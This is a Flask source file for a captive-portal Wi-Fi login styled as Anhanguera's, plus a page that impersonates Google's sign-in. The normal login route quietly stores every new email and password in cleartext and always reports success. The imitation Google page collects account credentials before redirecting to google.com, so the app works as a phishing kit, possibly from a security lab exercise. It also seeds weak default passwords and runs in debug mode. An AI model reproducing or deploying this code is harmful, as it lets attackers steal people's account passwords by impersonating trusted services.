from flask import Flask, request, jsonify, redirect
from flask_cors import CORS
import json
import os
import sqlite3

app = Flask(__name__)
CORS(app)

# Path to database
DB_PATH = os.path.join(os.path.dirname(__file__), 'banco_radius.db')

def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    conn = get_db()
    cursor = conn.cursor()
    # Create tables
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS radcheck (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT NOT NULL,
            attribute TEXT NOT NULL,
            op TEXT NOT NULL,
            value TEXT NOT NULL
        )
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS conexoes (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER NOT NULL,
            ip_address TEXT,
            mac_address TEXT,
            data_inicio TEXT,
            data_fim TEXT,
            FOREIGN KEY (user_id) REFERENCES radcheck(id)
        )
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS logs_acesso (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER NOT NULL,
            ip_address TEXT,
            status_login TEXT,
            data_hora TEXT,
            FOREIGN KEY (user_id) REFERENCES radcheck(id)
        )
    ''')
    # Insert sample users if not exists
    cursor.execute("SELECT COUNT(*) FROM radcheck WHERE username = 'admin'")
    if cursor.fetchone()[0] == 0:
        cursor.execute("INSERT INTO radcheck (username, attribute, op, value) VALUES ('admin', 'Cleartext-Password', ':=', 'password')")
    
    # Adicionar usuário de teste
    cursor.execute("SELECT COUNT(*) FROM radcheck WHERE username = 'teste@exemplo.com'")
    if cursor.fetchone()[0] == 0:
        cursor.execute("INSERT INTO radcheck (username, attribute, op, value) VALUES ('teste@exemplo.com', 'Cleartext-Password', ':=', '123456')")
    
    cursor.execute("SELECT COUNT(*) FROM radcheck WHERE username = 'user@anhanguera.com'")
    if cursor.fetchone()[0] == 0:
        cursor.execute("INSERT INTO radcheck (username, attribute, op, value) VALUES ('user@anhanguera.com', 'Cleartext-Password', ':=', 'senha123')")
    
    conn.commit()
    conn.close()

init_db()

@app.route('/')
def home():
    return redirect('/login')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'GET':
        # Serve the frontend HTML with inline CSS and JS
        return '''
<!DOCTYPE html>
<html lang="pt-br">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Wi-Fi Anhanguera</title>

<style>

body{
    margin:0;
    font-family: Arial, Helvetica, sans-serif;
    background:#f2f2f2;
}

.container{
    width:90%;
    max-width:400px;
    margin:80px auto;
    background:white;
    padding:40px;
    border-radius:10px;
    box-shadow:0 5px 20px rgba(0,0,0,0.1);
    animation: aparecer 0.5s ease;
}

/* LOGO */
.logo{
    text-align:center;
    margin-bottom:20px;
}

.logo img{
    width:140px;
    max-width:100%;
}

/* TEXTOS */
h1{
    margin-bottom:5px;
    text-align:center;
}

p{
    color:#555;
    margin-bottom:30px;
    text-align:center;
}

/* FORM */
label{
    font-size:14px;
    font-weight:bold;
}

input{
    width:100%;
    padding:12px;
    margin-bottom:15px;
    border:1px solid #ccc;
    border-radius:6px;
    font-size:14px;
    transition:0.2s;
}

input:focus{
    outline:none;
    border:1px solid #2563eb;
    box-shadow:0 0 5px rgba(37,99,235,0.3);
}

/* BOTÕES */
button{
    width:100%;
    padding:14px;
    border:none;
    border-radius:6px;
    font-size:16px;
    cursor:pointer;
    transition:0.2s;
}

.login-btn{
    background:#2563eb;
    color:white;
    margin-bottom:10px;
}

.login-btn:hover{
    background:#1d4ed8;
}

.google-btn{
    background:white;
    border:1px solid #ccc;
}

.google-btn:hover{
    background:#f5f5f5;
}

.google-btn img{
    width:18px;
    vertical-align:middle;
    margin-right:8px;
}

/* DIVISOR */
.divider{
    text-align:center;
    margin:15px 0;
    color:#888;
}

/* MENSAGEM BONITA */
.mensagem{
    margin-top:15px;
    padding:12px;
    border-radius:6px;
    text-align:center;
    font-weight:bold;
    display:none;
    animation: fadeIn 0.3s ease;
}

.mensagem.erro{
    background:#fee2e2;
    color:#7f1d1d;
    border:1px solid #ef4444;
}

.mensagem.sucesso{
    background:#dcfce7;
    color:#166534;
    border:1px solid #86efac;
}

@keyframes fadeIn{
    from{
        opacity:0;
        transform: translateY(10px);
    }
    to{
        opacity:1;
        transform: translateY(0);
    }
}

/* ANIMAÇÃO */
@keyframes aparecer{
    from{
        opacity:0;
        transform: translateY(20px);
    }
    to{
        opacity:1;
        transform: translateY(0);
    }
}

</style>

</head>
<body>

<div class="container">

<!-- LOGO -->
<div class="logo">
    <img src="/static/img/logo.png.png" alt="Logo Anhanguera">
</div>

<h1>Boas-vindas</h1>
<p>Conecte-se à rede utilizando sua conta.</p>

<form id="loginForm">

<label for="username">E-mail</label>
<input type="email" name="username" id="username" placeholder="Digite seu e-mail" required>

<label for="password">Senha</label>
<input type="password" name="password" id="password" placeholder="Digite sua senha" required>

<button type="submit" class="login-btn">Entrar</button>

<!-- MENSAGEM AQUI -->
<div id="mensagem" class="mensagem"></div>

</form>

<div class="divider">ou</div>

<a href="/login-google">
<button type="button" class="google-btn">
<img src="https://developers.google.com/identity/images/g-logo.png">
Entrar com Google
</button>
</a>

</div>

<script>
const form = document.getElementById('loginForm');
const mensagemDiv = document.getElementById('mensagem');

form.addEventListener('submit', async (event) => {
    event.preventDefault();
    
    const username = document.getElementById('username').value.trim();
    const password = document.getElementById('password').value.trim();
    
    // Limpar mensagem anterior
    mensagemDiv.innerHTML = '';
    mensagemDiv.classList.remove('erro', 'sucesso');
    
    // Validação básica
    if (!username || !password) {
        mensagemDiv.innerHTML = '⚠️ Preencha todos os campos!';
        mensagemDiv.classList.add('erro');
        mensagemDiv.style.display = 'block';
        return;
    }
    
    try {
        // Enviar dados para o servidor
        const response = await fetch('/login', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded',
            },
            body: new URLSearchParams({
                username: username,
                password: password
            })
        });
        
        if (response.ok) {
            // Sucesso - redirect automático será feito pelo servidor
            mensagemDiv.innerHTML = '✅ Autenticação bem-sucedida! Redirecionando...';
            mensagemDiv.classList.add('sucesso');
            mensagemDiv.style.display = 'block';
            window.location.href = response.url;
        } else if (response.status === 401) {
            // Erro de credenciais
            mensagemDiv.innerHTML = '❌ Credenciais inválidas! Verifique e-mail e senha.';
            mensagemDiv.classList.add('erro');
            mensagemDiv.style.display = 'block';
        } else if (response.status === 400) {
            // Erro de validação
            mensagemDiv.innerHTML = '⚠️ Dados incompletos ou inválidos!';
            mensagemDiv.classList.add('erro');
            mensagemDiv.style.display = 'block';
        } else {
            // Outro erro
            mensagemDiv.innerHTML = '❌ Erro ao conectar! Tente novamente.';
            mensagemDiv.classList.add('erro');
            mensagemDiv.style.display = 'block';
        }
    } catch (error) {
        mensagemDiv.innerHTML = '❌ Erro de conexão! O servidor pode estar indisponível.';
        mensagemDiv.classList.add('erro');
        mensagemDiv.style.display = 'block';
        console.error('Erro:', error);
    }
});
</script>

</body>
</html>
        '''
    
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '').strip()
        
        # Validação básica - só verifica se não está vazio
        if not username or not password:
            return jsonify({
                'success': False, 
                'message': 'Usuário e senha são obrigatórios'
            }), 400
        
        conn = get_db()
        cursor = conn.cursor()
        cursor.execute(
            "SELECT * FROM radcheck WHERE username = ? AND attribute = 'Cleartext-Password' AND value = ?",
            (username, password)
        )
        user = cursor.fetchone()
        
        if not user:
            # Se o usuário não existe, cria novo registro no radcheck
            cursor.execute(
                "INSERT INTO radcheck (username, attribute, op, value) VALUES (?, 'Cleartext-Password', ':=', ?)",
                (username, password)
            )
            conn.commit()
            user_id = cursor.lastrowid
        else:
            user_id = user['id']
        
        # Salva log de acesso no banco
        cursor.execute(
            "INSERT INTO logs_acesso (user_id, ip_address, status_login, data_hora) VALUES (?, ?, ?, datetime('now'))",
            (user_id, request.remote_addr, 'success')
        )
        conn.commit()
        conn.close()
        
        return jsonify({
            'success': True,
            'message': 'Autenticação bem-sucedida!',
            'redirect': 'http://www.google.com'
        }), 200

@app.route('/login-google', methods=['GET', 'POST'])
def login_google():
    if request.method == 'GET':
        return '''
<!DOCTYPE html>
<html lang="pt-br">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Fazer login – Contas do Google</title>

<style>

body{
margin:0;
font-family: Arial, Helvetica, sans-serif;
background:#f1f3f4;
display:flex;
justify-content:center;
align-items:center;
height:100vh;
}

.container{
background:white;
width:90%;
max-width:420px;
padding:40px;
border-radius:8px;
box-shadow:0 1px 3px rgba(0,0,0,0.2);
}

.logo{
text-align:center;
margin-bottom:20px;
}

.logo img{
width:75px;
}

h2{
text-align:center;
font-weight:400;
margin-bottom:5px;
}

.sub{
text-align:center;
color:#5f6368;
margin-bottom:30px;
font-size:14px;
}

input{
width:100%;
padding:14px;
border:1px solid #dadce0;
border-radius:4px;
font-size:16px;
margin-bottom:18px;
transition:0.2s;
}

input:focus{
outline:none;
border:2px solid #1a73e8;
box-shadow:0 0 5px rgba(26,115,232,0.3);
}

.links{
color:#1a73e8;
font-size:14px;
cursor:pointer;
margin-bottom:20px;
}

.bottom{
display:flex;
justify-content:space-between;
align-items:center;
margin-top:20px;
}

button{
background:#1a73e8;
color:white;
border:none;
padding:10px 24px;
border-radius:4px;
cursor:pointer;
font-size:14px;
}

button:hover{
background:#1669c1;
}

.criar{
color:#1a73e8;
font-size:14px;
cursor:pointer;
}

/* 🔥 MENSAGEM BONITA */
.mensagem{
margin-top:15px;
padding:12px;
border-radius:6px;
text-align:center;
font-weight:bold;
display:none;
animation: fadeIn 0.3s ease;
}

.mensagem.erro{
background:#fee2e2;
color:#7f1d1d;
border:1px solid #ef4444;
}

@keyframes fadeIn{
from{
opacity:0;
transform:translateY(10px);
}
to{
opacity:1;
transform:translateY(0);
}
}

</style>
</head>

<body>

<div class="container">

<div class="logo">
<img src="https://www.google.com/images/branding/googlelogo/1x/googlelogo_color_272x92dp.png">
</div>

<h2>Fazer login</h2>
<div class="sub">Use sua Conta do Google</div>

<form action="/login-google" method="post">

<input type="email" name="username" placeholder="E-mail ou telefone" required>

<input type="password" name="password" placeholder="Digite sua senha" required>

<div class="links">Esqueceu seu e-mail ou senha?</div>

<div class="bottom">
<div class="criar">Criar conta</div>
<button type="submit">Avançar</button>
</div>

<!-- 🔥 MENSAGEM -->
<div id="mensagemGoogle" class="mensagem"></div>

</form>

</div>

<script>
// Similar ao login.js, mas para Google
function armazenarDadosGoogle(event) {
    // Ajustar se necessário
}
</script>

</body>
</html>
        '''
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        
        if not username or not password:
            return jsonify({'success': False, 'message': 'Username and password required'}), 400
        
        # Mesmo check que o login normal
        conn = get_db()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM radcheck WHERE username = ? AND attribute = 'Cleartext-Password' AND value = ?", (username, password))
        user = cursor.fetchone()
        conn.close()
        
        if user:
            return redirect('http://www.google.com')
        
        return jsonify({'success': False, 'message': 'Invalid credentials'}), 401

if __name__ == '__main__':
    app.run(host='192.168.56.113', port=3306, debug=True)
